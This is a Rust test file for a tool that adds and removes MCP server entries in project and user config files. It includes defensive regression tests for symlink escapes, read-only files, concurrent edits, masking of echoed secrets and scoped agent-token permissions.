    let shown = add(&f.home, &p.preview_id, &pending)
        .await
        .unwrap_err()
        .to_string();
    assert!(shown.contains("was refused"), "{shown}");
    assert_no_secret("the error", &shown, &["synthetic-header-secret"]);
}

/// Mutant: the file was written in place instead of a temporary file
/// renamed over it. Someone who opened the file before the remove (graff
/// starting in another chat) reads the old file whole, never a truncated
/// or half-written one.
#[tokio::test]
async fn a_reader_who_opened_the_file_before_a_remove_reads_the_old_file_whole() {
    use std::io::Read;
    let f = Fixture::new();
    let mut reader = std::fs::File::open(f.project_file()).unwrap();
    remove(
        &f.home,
        Some(&f.project),
        "acme-docs",
        McpServerScope::Project,
    )
    .await
    .expect("removed");
    let mut seen = String::new();
    reader.read_to_string(&mut seen).unwrap();
    assert_eq!(seen, PROJECT_CONFIG);
    assert_eq!(servers_in(&f.project_file()), ["acme-board"]);
}

/// Mutant: the link was replaced by a plain file. A user config kept in a
/// dotfiles folder and linked into place is edited where it lives.
#[tokio::test]
async fn remove_edits_a_linked_user_config_where_it_lives() {
    let f = Fixture::new();
    let dotfiles = f.home.join("dotfiles");
    std::fs::create_dir_all(&dotfiles).unwrap();
    std::fs::rename(f.user_file(), dotfiles.join("mcp.json")).unwrap();
    std::os::unix::fs::symlink(dotfiles.join("mcp.json"), f.user_file()).unwrap();
    remove(&f.home, Some(&f.project), "acme-docs", McpServerScope::User)
        .await
        .expect("removed");
    assert!(
        std::fs::symlink_metadata(f.user_file())
            .unwrap()
            .file_type()
            .is_symlink(),
        "the link is still a link"
    );
    assert_eq!(servers_in(&dotfiles.join("mcp.json")), ["acme-wiki"]);
}

/// Mutant: a project-level add went ahead after its folder was gone.
#[tokio::test]
async fn a_project_folder_gone_before_the_confirmation_adds_nothing() {
    let f = Fixture::new();
    let pending = PendingAdds::new();
    let p = preview(
        &f,
        &pending,
        "https://mcp.example.test/sse",
        McpServerScope::Project,
    )
    .await;
    std::fs::remove_dir_all(&f.project).unwrap();
    let err = add(&f.home, &p.preview_id, &pending).await.unwrap_err();
    assert_eq!(
        err.to_string(),
        "This project's folder isn't there any more, so nothing was added."
    );
    assert!(f.adds().is_empty());
}

/// Mutant: names were matched ignoring case.
#[tokio::test]
async fn remove_matches_the_name_exactly() {
    let f = Fixture::new();
    let before = f.files();
    let err = remove(
        &f.home,
        Some(&f.project),
        "ACME-DOCS",
        McpServerScope::Project,
    )
    .await
    .unwrap_err();
    assert_eq!(
        err.to_string(),
        "ACME-DOCS isn't in this project's .mcp.json."
    );
    assert_eq!(f.files(), before);
}

/// Mutant: a missing user config read as unreadable.
#[tokio::test]
async fn remove_at_user_level_with_no_user_file_says_the_server_isnt_there() {
    let f = Fixture::new();
    std::fs::remove_file(f.user_file()).unwrap();
    let err = remove(&f.home, Some(&f.project), "acme-docs", McpServerScope::User)
        .await
        .unwrap_err();
    assert_eq!(
        err.to_string(),
        "acme-docs isn't in your user-level servers (~/.codegraff/mcp.json)."
    );
    assert!(!f.user_file().exists());
}

// ---------------------------------------------- breaker: attack pass
//
// Defects the attack pass found. Each failed before its fix.

/// JSON with `mcpServers` twice: Remove edited the first block and wrote
/// that edit over both, so the second block's servers were lost. A file
/// like that is refused, as one that doesn't parse is.
#[tokio::test]
async fn remove_refuses_a_file_with_two_mcp_servers_blocks() {
    let f = Fixture::new();
    let twice = r#"{
  "mcpServers": { "acme-docs": { "command": "npx" } },
  "mcpServers": { "acme-board": { "url": "https://mcp.acme.test/board" }, "acme-wiki": { "command": "uvx" } }
}
"#;
    std::fs::write(f.project_file(), twice).unwrap();
    let err = remove(
        &f.home,
        Some(&f.project),
        "acme-docs",
        McpServerScope::Project,
    )
    .await
    .unwrap_err();
    assert_eq!(
        err.to_string(),
        "This project's .mcp.json couldn't be read, so nothing was removed."
    );
    assert_eq!(std::fs::read_to_string(f.project_file()).unwrap(), twice);
}

/// A file indented with four spaces and CRLF line endings came back with
/// two-space keys, LF endings and its kept servers' own indentation, so a
/// project's diff touched every line. Only the removed server's lines go.
#[tokio::test]
async fn remove_keeps_every_other_line_of_the_file_as_it_was() {
    let lines = [
        "{",
        "    \"mcpServers\": {",
        "        \"acme-board\": {",
        "            \"url\": \"https://mcp.acme.test/board\"",
        "        },",
        "        \"acme-docs\": {",
        "            \"command\": \"npx\"",
        "        },",
        "        \"acme-wiki\": {",
        "            \"command\": \"uvx\"",
        "        }",
        "    },",
        "    \"x-synthetic-extra\": true",
        "}",
        "",
    ];
    let original = lines.join("\r\n");
    let without = |drop: &[usize]| {
        lines
            .iter()
            .enumerate()
            .filter(|(i, _)| !drop.contains(i))
            .map(|(_, l)| *l)
            .collect::<Vec<_>>()
            .join("\r\n")
    };
    // The middle server: its own four lines go.
    let f = Fixture::new();
    std::fs::write(f.project_file(), &original).unwrap();
    remove(
        &f.home,
        Some(&f.project),
        "acme-docs",
        McpServerScope::Project,
    )
    .await
    .expect("removed");
    assert_eq!(
        std::fs::read_to_string(f.project_file()).unwrap(),
        without(&[5, 6, 7])
    );
    // The last server: its lines and the comma before it go.
    std::fs::write(f.project_file(), &original).unwrap();
    remove(
        &f.home,
        Some(&f.project),
        "acme-wiki",
        McpServerScope::Project,
    )
    .await
    .expect("removed");
    let mut want = without(&[8, 9, 10]);
    want = want.replacen("        },\r\n    },", "        }\r\n    },", 1);
    assert_eq!(std::fs::read_to_string(f.project_file()).unwrap(), want);
}

/// A cloned project's `.mcp.json` can be a link to any file of the
/// person's (`../../.claude.json`). Remove on one of its rows edited that
/// file. A project file that links outside the project is left alone.
#[tokio::test]
async fn remove_refuses_a_project_file_that_links_outside_the_project() {
    let f = Fixture::new();
    let elsewhere = f.home.join("synthetic-other-app.json");
    std::fs::write(&elsewhere, PROJECT_CONFIG).unwrap();
    std::fs::remove_file(f.project_file()).unwrap();
    std::os::unix::fs::symlink(&elsewhere, f.project_file()).unwrap();
    let err = remove(
        &f.home,
        Some(&f.project),
        "acme-docs",
        McpServerScope::Project,
    )
    .await
    .unwrap_err();
    assert_eq!(
        err.to_string(),
        "This project's .mcp.json links to a file outside the project, so nothing was removed."
    );
    assert_eq!(std::fs::read_to_string(&elsewhere).unwrap(), PROJECT_CONFIG);
    assert!(
        std::fs::symlink_metadata(f.project_file())
            .unwrap()
            .file_type()
            .is_symlink()
    );
}

/// A file the person made read-only was replaced anyway (a rename over it
/// needs only the folder to be writable).
#[tokio::test]
async fn remove_leaves_a_read_only_file_alone() {
    use std::os::unix::fs::PermissionsExt;
    let f = Fixture::new();
    std::fs::set_permissions(f.project_file(), std::fs::Permissions::from_mode(0o444)).unwrap();
    let err = remove(
        &f.home,
        Some(&f.project),
        "acme-docs",
        McpServerScope::Project,
    )
    .await
    .unwrap_err();
    assert_eq!(
        err.to_string(),
        "This project's .mcp.json is read-only, so nothing was removed."
    );
    assert_eq!(
        std::fs::read_to_string(f.project_file()).unwrap(),
        PROJECT_CONFIG
    );
    let mode = std::fs::metadata(f.project_file())
        .unwrap()
        .permissions()
        .mode()
        & 0o777;
    assert_eq!(mode, 0o444);
}

/// Two windows' Removes at once each read the file, dropped their server
/// and wrote the rest back: the second write brought the first's server
/// back. Removes of one file take turns.
#[tokio::test(flavor = "multi_thread", worker_threads = 8)]
async fn removes_at_the_same_time_each_take_effect() {
    let f = Fixture::new();
    let names: Vec<String> = (0..12).map(|i| format!("acme-{i:02}")).collect();
    let servers: serde_json::Map<String, Value> = names
        .iter()
        .chain(["acme-kept".to_string()].iter())
        .map(|n| (n.clone(), json!({ "command": n })))
        .collect();
    std::fs::write(
        f.project_file(),
        serde_json::to_string_pretty(&json!({ "mcpServers": servers })).unwrap(),
    )
    .unwrap();
    let barrier = std::sync::Arc::new(tokio::sync::Barrier::new(names.len()));
    let mut tasks = Vec::new();
    for name in names.clone() {
        let home = f.home.clone();
        let project = f.project.clone();
        let barrier = barrier.clone();
        tasks.push(tokio::spawn(async move {
            barrier.wait().await;
            remove(&home, Some(&project), &name, McpServerScope::Project).await
        }));
    }
    for t in tasks {
        t.await.unwrap().expect("each remove succeeds");
    }
    assert_eq!(servers_in(&f.project_file()), ["acme-kept"]);
}

/// graff's words can carry a secret in another spelling than the paste's:
/// percent-decoded from a URL, or JSON-escaped. Those are masked too.
#[tokio::test]
async fn a_graff_failure_that_echoes_a_secret_in_another_spelling_is_masked() {
    let f = Fixture::new();
    let pending = PendingAdds::new();
    let p = preview(
        &f,
        &pending,
        r#"{"mcpServers":{"acme-board":{"url":"https://mcp.acme.test/board?token=synthetic%2Burl%2Btoken","headers":{"X-Acme-Key":"synthetic\"quoted\"secret"}}}}"#,
        McpServerScope::User,
    )
    .await;
    std::fs::write(
        f.home.join("add-fails.txt"),
        "mcp add: token=synthetic+url+token rejected; headers {\"X-Acme-Key\":\"synthetic\\\"quoted\\\"secret\"}: permission denied\n",
    )
    .unwrap();
    let shown = add(&f.home, &p.preview_id, &pending)
        .await
        .unwrap_err()
        .to_string();
    assert!(shown.contains("permission denied"), "{shown}");
    assert_no_secret(
        "the error",
        &shown,
        &[
            "synthetic+url+token",
            "url+token",
            "quoted\\\"secret",
            "synthetic\\\"quoted",
        ],
    );
}

/// Breaker (P15, E32): the token's dismissal refusal keys on a proposal's
/// request-id prefix, at the start only. Any other question it may still
/// dismiss, even one whose id holds the prefix further in.
#[tokio::test]
async fn an_agent_token_refuses_only_a_dismissal_of_a_proposal_by_its_prefix() {
    let scoped = McpScopedRpc::new(std::sync::Arc::new(Echo));
    for request_id in [
        "branch-drift-mcp-proposal-1",
        "q-mcp-proposal-",
        "MCP-PROPOSAL-1",
    ] {
        scoped
            .handle(
                methods::QUEUE_COMMAND,
                json!({ "chatId": "chat-synthetic", "command": {
                    "kind": "dismissInput", "requestId": request_id,
                } }),
            )
            .await
            .unwrap_or_else(|e| panic!("{request_id}: {e}"));
    }
}
